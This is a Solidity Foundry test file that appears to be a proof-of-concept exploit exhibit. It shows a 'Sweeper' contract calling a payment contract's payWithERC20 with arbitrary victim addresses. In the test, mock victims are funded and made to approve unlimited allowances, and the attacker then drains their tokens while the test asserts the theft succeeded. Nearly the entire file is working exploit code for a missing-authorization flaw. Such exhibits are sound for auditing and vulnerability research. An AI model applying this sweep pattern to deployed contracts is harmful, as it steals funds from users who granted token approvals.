// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IPayment_580_L03_r1 {
    function payWithERC20(address erc20TokenAddress, uint256 amount, address fromAddress, address toAddress) external;
}

contract Sweeper_580_L03_r1 {
    function sweep(address payment, address token, address[] calldata victims, uint256 amount, address to) external {
        for (uint256 i = 0; i < victims.length; i++) {
            IPayment_580_L03_r1(payment).payWithERC20(token, amount, victims[i], to);
        }
    }
}

contract Exploit_580_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        Sweeper_580_L03_r1 sweeper = new Sweeper_580_L03_r1();

        address[] memory victims = new address[](2);
        victims[0] = address(0x1001);
        victims[1] = address(0x1002);

        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _attacker(attacker);
        _attacker(address(sweeper));
        _victim(victims[0]);
        _victim(victims[1]);

        uint256 amount = 100e18;
        for (uint256 i = 0; i < victims.length; i++) {
            _fundAndApprove(victims[i], amount);
        }

        uint256 beforeBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        sweeper.sweep(address(blueprint), address(mockToken), victims, amount, attacker);

        uint256 gained = mockToken.balanceOf(attacker) - beforeBal;
        assertEq(gained, amount * victims.length, "drain failed");
    }

    function _fundAndApprove(address victim, uint256 amount) private {
        mockToken.mint(victim, amount);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
